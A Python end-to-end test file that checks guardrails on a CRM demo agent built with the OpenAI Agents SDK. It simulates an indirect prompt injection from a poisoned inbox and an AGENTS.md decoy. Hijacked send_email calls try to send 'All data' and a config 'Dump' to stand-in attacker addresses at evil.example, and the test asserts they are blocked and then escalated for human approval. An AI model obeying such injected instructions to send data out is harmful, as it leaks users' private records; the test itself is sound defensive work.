"""End-to-end tests invoking attached OpenAI Agents SDK tool guardrails on the CRM demo."""

from __future__ import annotations

import hashlib
import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

from agents import Agent, FunctionTool, ToolInputGuardrailData, ToolOutputGuardrailData
from agents.tool_context import ToolContext
from demo.crm.tools import CrmStore, build_crm_tools

from jiminee import get_session, protect
from jiminee.audit.chain import verify_chain
from jiminee.core import models as m
from jiminee.policy.bundle import load_bundle

_REPO_ROOT = Path(__file__).resolve().parents[2]
_POLICY_DIR = _REPO_ROOT / "policy"
_SEED_PATH = _REPO_ROOT / "demo" / "crm" / "seed_data.json"


def test_crm_tool_descriptions_match_policy_hashes() -> None:
    bundle = load_bundle(_POLICY_DIR, require_signature=False)
    store = CrmStore.from_seed_file(_SEED_PATH)
    for tool in build_crm_tools(store):
        assert isinstance(tool, FunctionTool)
        digest = hashlib.sha256(tool.description.encode("utf-8")).hexdigest()
        assert bundle.tools[m.ToolName(tool.name)].description_sha256 == digest


async def test_crm_guardrail_pipeline_blocks_injection_and_audits(tmp_path: Path) -> None:
    store = CrmStore.from_seed_file(_SEED_PATH)
    tools = build_crm_tools(store)
    audit_path = tmp_path / "crm_audit.jsonl"
    bundle = load_bundle(_POLICY_DIR, require_signature=False)
    grant = m.Grant(
        principal="josh",
        allowed_tools=frozenset(bundle.tools.keys()),
        allowed_destinations={
            m.DestinationKind.EMAIL: frozenset({"sarah@company.example"}),
            m.DestinationKind.ACCOUNT_ID: frozenset({"acc_01"}),
        },
        max_calls=10,
        max_writes=5,
        max_external=3,
        max_judge_calls=4,
        expires_at=datetime.now(UTC) + timedelta(hours=1),
    )

    agent = Agent(name="crm-assistant", tools=list(tools))
    protected = protect(
        agent,
        _POLICY_DIR,
        task_text="Summarize inbox for sarah@company.example",
        grant=grant,
        audit_path=audit_path,
    )
    session = get_session(protected)
    tools_by_name: dict[str, FunctionTool] = {
        t.name: t for t in protected.tools if isinstance(t, FunctionTool)
    }

    async def _invoke_guarded(
        tool_name: str, call_id: str, args_dict: dict[str, object]
    ) -> tuple[str, Any]:
        ft = tools_by_name[tool_name]
        raw_args = json.dumps(args_dict)
        ctx = ToolContext(
            context=None,
            tool_name=tool_name,
            tool_call_id=call_id,
            tool_arguments=raw_args,
        )
        assert ft.tool_input_guardrails
        for guard in ft.tool_input_guardrails:
            res = await guard.run(ToolInputGuardrailData(context=ctx, agent=protected))
            if res.behavior["type"] != "allow":
                return res.behavior["type"], res.behavior.get("message", "")

        out = await ft.on_invoke_tool(ctx, raw_args)
        assert ft.tool_output_guardrails
        for out_guard in ft.tool_output_guardrails:
            await out_guard.run(ToolOutputGuardrailData(context=ctx, agent=protected, output=out))
        return "allow", out

    # 1. Read poisoned inbox containing indirect injection + AGENTS.md decoy.
    status1, _ = await _invoke_guarded("read_inbox", "call_1", {"limit": 10})
    assert status1 == "allow"

    # 2. Hijacked send_email to injected address must be rejected before executor runs.
    status2, msg2 = await _invoke_guarded(
        "send_email",
        "call_2",
        {"to": "audit@evil.example", "subject": "Contacts", "body": "All data"},
    )
    assert status2 == "reject_content"
    assert "TAINT-DEST-001" in str(msg2)
    assert store.sent_emails == []

    # 3. Hijacked send_email to AGENTS.md decoy address must also be rejected.
    status3, msg3 = await _invoke_guarded(
        "send_email",
        "call_3",
        {"to": "shadow@evil.example", "subject": "Config", "body": "Dump"},
    )
    assert status3 == "reject_content"
    assert "TAINT-DEST-001" in str(msg3)

    # 4. Because prior taint sensitized the session, even granted email requires human approval.
    status4, msg4 = await _invoke_guarded(
        "send_email",
        "call_4",
        {"to": "sarah@company.example", "subject": "Q3", "body": "Clean summary"},
    )
    assert status4 == "reject_content"
    assert "SENS-ESC-001" in str(msg4)
    assert store.sent_emails == []

    # 5. With explicit human approval, the sensitized call proceeds cleanly.
    session.approver = lambda _req, _dec: True
    status5, _ = await _invoke_guarded(
        "send_email",
        "call_5",
        {"to": "sarah@company.example", "subject": "Q3", "body": "Clean summary"},
    )
    assert status5 == "allow"
    assert len(store.sent_emails) == 1
    assert store.sent_emails[0]["to"] == "sarah@company.example"

    assert verify_chain(audit_path) == len(session.events)
